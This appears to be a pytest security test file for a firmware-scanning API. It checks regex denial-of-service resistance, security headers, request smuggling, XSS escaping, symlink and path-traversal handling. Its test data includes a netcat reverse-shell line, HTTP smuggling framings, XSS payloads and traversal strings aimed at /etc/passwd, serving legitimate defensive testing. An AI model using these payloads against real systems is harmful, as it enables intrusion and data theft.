"""Attacks on the web layer and on the detection regexes. See docs/SECURITY.md."""

from __future__ import annotations

import socket
import threading
import time

import pytest
import uvicorn
from fastapi.testclient import TestClient

from api import auth, hosted
from api import main as api_main
from engine import backdoor, compare, secrets, utils
from engine.binary_analyzer import strings_analyzer

client = TestClient(api_main.app)
RULES = {r["id"]: r["pattern"] for r in secrets._load_secret_rules(None)}
SERVICES = {r["id"]: r["pattern"] for r in backdoor._load_rules(None)["service_rules"]}


@pytest.fixture(autouse=True)
def _without_login(monkeypatch, request):
    """These tests are about the layer in front of the accounts; tests/test_auth.py covers login."""
    if "signed_in" not in request.fixturenames:
        monkeypatch.setattr(auth, "REQUIRE_LOGIN", False)


def _rule(name: str):
    return secrets.re.compile({**RULES, **SERVICES}[name], secrets.re.MULTILINE).search


PERSISTENCE = {p[0]: p[1].search for p in backdoor._PERSISTENCE_PATTERNS}
CRYPTO = {p[0]: p[1].search for p in secrets._WEAK_CRYPTO_CONFIG_PATTERNS}
TLS, CIPHER = CRYPTO.values()
SIZE = 512 * 1024  # the largest text file the secret and backdoor scanners read


def _fill(unit: str) -> str:
    return unit * (SIZE // len(unit))


HOSTILE = [
    (_rule("netcat_bind_shell"), _fill("nc ")),
    (_rule("dropbear_blank_password"), _fill("dropbear ")),
    (_rule("ssh_permit_root_or_empty"), _fill("\n")),
    (_rule("ftp_server_enabled"), _fill("tcpsvd ")),
    (PERSISTENCE["reverse_shell_persistence"], _fill("python -c ")),
    (TLS, _fill("SSLProtocol ")),
    (CIPHER, _fill("Ciphers=")),
    (CIPHER, "Ciphers" + " " * SIZE + "x"),
    (_rule("snmp_default_community"), _fill("snmp")),
    (_rule("snmp_default_community"), "rocommunity" + " " * SIZE + "x"),
    (_rule("jwt_token"), _fill("-eyJ")),
    (_rule("wifi_credentials"), _fill("\n")),
    (_rule("hardcoded_config_password"), _fill("\n")),
    (_rule("hardcoded_config_password"), _fill("secret")),
    (secrets._ENTROPY_ASSIGNMENT_RE.search, _fill("\n")),
    (secrets._ENTROPY_ASSIGNMENT_RE.search, _fill("token")),
    (secrets._PEM_KEY_BLOCK_RE.search, "-----BEGIN PRIVATE KEY-----" + " " * SIZE + "!"),
    (secrets._PEM_KEY_BLOCK_RE.search, _fill("-----BEGIN PRIVATE KEY-----\n")),
    (utils.mask_credentials, "-u" + "=" * SIZE),
    (utils.mask_credentials, _fill("-u=")),
    (strings_analyzer._COMPILER_STR_RE.search, _fill("GCC:(")),
    (compare._KERNEL_VER_RE.search, "/lib/modules/1.1." + "1" * SIZE),
]


@pytest.mark.parametrize("search,text", HOSTILE, ids=range(len(HOSTILE)))
def test_hostile_text_does_not_freeze_a_regex(search, text) -> None:
    started = time.perf_counter()
    search(text)
    assert time.perf_counter() - started < 3.0  # these took from 44 seconds to hours before


@pytest.mark.parametrize(
    "search,text",
    [
        (_rule("netcat_bind_shell"), "nc nc -l -p 4444"),
        (_rule("netcat_bind_shell"), "busybox nc 10.0.0.1 1 -e /bin/sh"),
        (_rule("dropbear_blank_password"), "dropbear -p 22 -B"),
        (_rule("ssh_permit_root_or_empty"), "x\n\n  PermitRootLogin yes"),
        (_rule("ftp_server_enabled"), "tcpsvd 0 21 ftpd -w /"),
        (PERSISTENCE["reverse_shell_persistence"], "python3 -c 'import socket'"),
        (TLS, "ssl_protocols TLSv1 TLSv1.2;"),
        (CIPHER, "Ciphers aes128-ctr,arcfour"),
        (CIPHER, "Ciphers =\n\n  RC4"),
        (CIPHER, "SSLCipherSuite HIGH:MD5"),
        (_rule("snmp_default_community"), "snmpd.community = public"),
        (_rule("snmp_default_community"), "rocommunity   public"),
        (_rule("jwt_token"), "t=Bearer-eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.c2lnbmF0dXJlMTIz"),
        (_rule("wifi_credentials"), "\n\n\toption key 'MySecretPass1'"),
        (_rule("hardcoded_config_password"), "  admin_password_backup = hunter2hunter"),
        (secrets._ENTROPY_ASSIGNMENT_RE.search, "my_api_key_v2: Zm9vYmFyYmF6cXV4MTIzNDU2"),
        (secrets._PEM_KEY_BLOCK_RE.search, "-----BEGIN PRIVATE KEY-----\n" + "QUJD" * 16 + "\n-----END PRIVATE KEY-----"),
        (strings_analyzer._COMPILER_STR_RE.search, "GCC: (OpenWrt GCC (r1) 7.3.0) 7.3.0"),
        (compare._KERNEL_VER_RE.search, "/lib/modules/4.14.221-rc1/x.ko"),
    ],
)
def test_rewritten_regexes_still_detect(search, text) -> None:
    assert search(text)


def test_passwords_are_still_masked() -> None:
    for line in ("curl -u admin:hunter2 x", "curl --user=admin:hunter2 x", "a -u=-u=admin:hunter2"):
        assert "hunter2" not in utils.mask_credentials(line)


def test_security_headers_on_answers_errors_and_cors() -> None:
    for response in (client.get("/api/health"), client.get("/api/nope"), TestClient(hosted.app).get("/health")):
        assert response.headers["cache-control"] == "no-store"
        assert response.headers["x-content-type-options"] == "nosniff"
        assert response.headers["x-frame-options"] == "DENY"
        assert response.headers["referrer-policy"] == "no-referrer"
        assert "Origin" in response.headers["vary"]
    evil = client.get("/api/health", headers={"Origin": "https://evil.example"})
    assert "access-control-allow-origin" not in evil.headers


def test_rate_limit_answer_also_gets_the_headers(monkeypatch) -> None:
    monkeypatch.setattr(api_main.rate_limiter, "hit", lambda *a, **k: 30)
    response = client.get("/api/scans")
    assert response.status_code == 429
    assert response.headers["cache-control"] == "no-store"


def test_forwarding_headers_do_not_change_the_answer() -> None:
    forged = {"Host": "evil.example", "X-Forwarded-Host": "evil.example", "X-Original-URL": "/api/stats", "X-Forwarded-Proto": "http"}
    assert client.get("/api/health", headers=forged).json() == client.get("/api/health").json()


def test_host_check_is_off_by_default_and_configurable(monkeypatch) -> None:
    from starlette.applications import Starlette

    from api.security import SecurityMiddleware

    monkeypatch.setenv("FIRMSCOPE_ALLOWED_HOSTS", "localhost,backend")
    app = Starlette()
    app.add_middleware(SecurityMiddleware)
    guarded = TestClient(app, base_url="http://backend:8000")
    assert guarded.get("/x").status_code == 404
    assert guarded.get("/x", headers={"Host": "evil.example"}).status_code == 400


def test_oversized_requests_are_refused() -> None:
    assert client.get("/api/scans/" + "a" * 600).status_code == 414
    assert client.get("/api/scans?x=" + "a" * 3000).status_code == 414
    assert client.get("/api/scans", headers={"X-API-Key": "k" * 5000}).status_code == 431
    assert client.get("/api/scans", headers={"X-Pad": "p" * 40000}).status_code == 431
    big = b'{"original_scan_id": "' + b"a" * 70000 + b'"}'
    json_type = {"Content-Type": "application/json"}
    assert client.post("/api/comparisons", content=big, headers=json_type).status_code == 413
    chunked = client.post("/api/comparisons", content=iter([big[:40000], big[40000:]]), headers=json_type)
    assert chunked.status_code == 413
    long_password = client.post("/api/scans", files={"file": ("a.bin", b"x")}, data={"password": "p" * 2000})
    assert long_password.status_code == 422


def test_crlf_and_control_characters_in_file_names() -> None:
    assert utils.sanitize_filename("a\r\nSet-Cookie: x\x00\x1b.bin") == "a__Set-Cookie__x__.bin"
    assert len(utils.sanitize_filename("a" * 1000)) <= 180


def test_api_key_wrong_long_and_non_ascii(monkeypatch) -> None:
    monkeypatch.setattr(api_main, "API_KEY", "k" * 52 + "-tail")
    status = lambda key: client.get("/api/stats", headers={"X-API-Key": key} if key else {}).status_code
    assert status(None) == 401
    assert status("k" * 52) == 401  # nothing is cut off at 52 or 72 characters
    assert status(b"\xff\xfe") == 401
    assert status("k" * 52 + "-tail") == 200
    monkeypatch.setattr(api_main, "API_KEY", "schl\u00fcssel")
    assert status("schl\u00fcssel".encode("utf-8")) == 200
    assert status(b"schlussel") == 401


def test_there_is_no_saml_2fa_graphql_or_jwt_endpoint() -> None:
    paths = " ".join(getattr(r, "path", "") for app in (api_main.app, hosted.app) for r in app.routes if not getattr(r, "path", "").startswith("/docs")).lower()
    for word in ("saml", "sso", "otp", "2fa", "mfa", "graphql", "jwt", "oauth"):
        assert word not in paths
    for path in ("/saml/acs", "/graphql", "/api/token", "/api/2fa"):
        assert client.post(path).status_code in (401, 403, 404)  # nothing answers there


SMUGGLING = [
    b"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n",
    b"Content-Length: 0\r\nContent-Length: 5\r\n\r\nhello",
    b"Content-Length: 2\r\nContent-Length: 2\r\n\r\n{}",
    b"Transfer-Encoding: xchunked\r\n\r\n0\r\n\r\n",
    b"Transfer-Encoding : chunked\r\n\r\n0\r\n\r\n",
    b"Transfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\n\r\n0\r\n\r\n",
    b"Transfer-Encoding: gzip, chunked\r\n\r\n0\r\n\r\n",
    b"Transfer-Encoding:\r\n chunked\r\n\r\n0\r\n\r\n",
]


@pytest.mark.parametrize("parser", ["httptools", "h11"])
def test_ambiguous_framing_is_refused_on_the_wire(parser: str) -> None:
    pytest.importorskip(parser)
    with socket.socket() as free:
        free.bind(("127.0.0.1", 0))
        port = free.getsockname()[1]
    server = uvicorn.Server(uvicorn.Config(api_main.app, port=port, http=parser, lifespan="off", log_level="critical"))
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()
    try:
        while not server.started:
            time.sleep(0.05)
        smuggled = b"GET /api/health HTTP/1.1\r\nHost: localhost\r\n\r\n"
        start = b"POST /api/comparisons HTTP/1.1\r\nHost: localhost\r\n"
        requests = [start + framing + smuggled for framing in SMUGGLING]
        if parser == "httptools":  # the parser the app runs with; h11 reads a bare LF as a line end
            requests.append(b"GET /api/health HTTP/1.1\nHost: localhost\n\n")
        if parser == "h11":  # h11 merges identical lengths and unfolds old folded headers, as RFC 9112 allows
            del requests[7], requests[2]
        for request in requests:
            with socket.create_connection(("127.0.0.1", port), 2) as conn:
                conn.sendall(request)
                answer = b""
                try:
                    while data := conn.recv(65536):  # ends only when the server closes
                        answer += data
                except ConnectionError:
                    pass
            assert answer.count(b"HTTP/1.1 ") <= 1, request
            assert not answer or answer.startswith((b"HTTP/1.1 400", b"HTTP/1.1 501")), (request, answer[:100])
    finally:
        server.should_exit = True
        thread.join(5)


def test_forged_forwarded_address_does_not_reset_the_rate_limit_on_the_wire(monkeypatch) -> None:
    import http.client

    monkeypatch.delenv("FORWARDED_ALLOW_IPS", raising=False)
    seen: list[str] = []
    monkeypatch.setattr(api_main.rate_limiter, "hit", lambda client, group: seen.append(client) or 0)
    with socket.socket() as free:
        free.bind(("127.0.0.1", 0))
        port = free.getsockname()[1]
    server = uvicorn.Server(uvicorn.Config(api_main.app, port=port, lifespan="off", log_level="critical"))
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()
    try:
        while not server.started:
            time.sleep(0.05)
        for i in range(3):
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request("GET", "/api/nope", headers={"X-Forwarded-For": f"9.9.9.{i}"})
            conn.getresponse().read()
            conn.close()
    finally:
        server.should_exit = True
        thread.join(5)
    assert seen == ["127.0.0.1"] * 3


@pytest.mark.parametrize("origin", ["https://evil.example", "null", "https://firmscope-lac.vercel.app.evil.example", None])
def test_foreign_websocket_origin_is_closed_before_any_data(origin) -> None:
    from starlette.websockets import WebSocketDisconnect

    with pytest.raises(WebSocketDisconnect) as closed:
        with TestClient(hosted.app).websocket_connect("/ws", headers={"Origin": origin} if origin else {}) as ws:
            ws.receive_json()
    assert closed.value.code == 1008


PAYLOAD = '{{7*7}}{% for x in y %}<script>alert(1)</script>"><img src=x onerror=alert(2)> javascript:alert(3)'


def _hostile_scan(scan_id: str, findings: int = 1) -> dict:
    finding = {
        "module": "secret_scanner", "type": PAYLOAD, "severity": PAYLOAD, "title": PAYLOAD, "file": PAYLOAD,
        "evidence": PAYLOAD, "cve": PAYLOAD, "recommendation": PAYLOAD, "category": PAYLOAD, "confidence": 0.5, "cvss": 5.0,
    }
    return {
        "id": scan_id, "status": "completed", "filename": PAYLOAD, "sha256": PAYLOAD, "arch": PAYLOAD,
        "findings": [finding] * findings, "components": [{"name": PAYLOAD, "version": PAYLOAD, "confidence": 0.5}],
    }


def test_firmware_text_is_plain_text_in_both_reports() -> None:
    from api.report_gen import render_comparison_html_report, render_html_report

    original = _hostile_scan("a")
    updated = {**_hostile_scan("b"), "findings": []}
    for page in (render_html_report(original), render_comparison_html_report(compare.compare_scans(original, updated))):
        assert "<script>alert" not in page and "<img src=x" not in page
        assert 'href="javascript:' not in page
        assert "{{7*7}}" in page  # shown as written, never evaluated
        assert "window.print()" in page


def test_online_comparison_refuses_an_oversized_document() -> None:
    import gzip
    import json

    pair = {"original": _hostile_scan("a", hosted.MAX_COMPARE_ITEMS + 1), "updated": _hostile_scan("b", 0)}
    body = gzip.compress(json.dumps(pair).encode())
    with TestClient(hosted.app).websocket_connect("/ws", headers={"Origin": "http://localhost:5173"}) as ws:
        ws.send_json({"op": "compare", "size": len(body)})
        assert ws.receive_json()["type"] == "ready"
        ws.send_bytes(body)
        while (message := ws.receive_json())["type"] != "error":
            assert message["type"] != "result"
    assert message["detail"] == "These two scans could not be compared."


def test_no_xml_parser_and_no_dynamic_code_in_the_application() -> None:
    import re
    from pathlib import Path

    root = Path(__file__).resolve().parent.parent
    forbidden = re.compile(
        r"^\s*(?:from|import)\s+(?:xml\b|lxml|xmltodict|plistlib|pickle)|\b(?:eval|exec|from_string)\(|\|\s*safe\b",
        re.MULTILINE,
    )
    files = [*root.glob("api/*.py"), *root.glob("engine/**/*.py"), *root.glob("reports/templates/*.html")]
    assert len(files) > 20
    assert not [f.name for f in files if forbidden.search(f.read_text(encoding="utf-8"))]


def test_zip_symlink_cannot_point_outside_the_extraction_folder(tmp_path) -> None:
    import zipfile

    from engine import extractor

    link = zipfile.ZipInfo("rootfs/etc/shadow")
    link.create_system = 3
    link.external_attr = 0o120777 << 16
    with zipfile.ZipFile(tmp_path / "link.zip", "w") as archive:
        archive.writestr(link, "../../../../secret")
        archive.writestr("rootfs/bin/sh", "x")
    result = extractor.extract(str(tmp_path / "link.zip"), str(tmp_path / "out"))
    assert not list((tmp_path / "out").rglob("shadow"))
    assert any("symlink" in w.lower() for w in result.warnings)


def test_scan_ids_and_report_formats_cannot_leave_their_place() -> None:
    for path in ("/api/scans/..%2f..%2fetc%2fpasswd", "/api/scans/%2e%2e", "/api/scans/..%5c..%5cx/report"):
        assert client.get(path).status_code in (404, 405)
    assert client.get("/api/scans/x/report?format=../../etc").status_code == 422
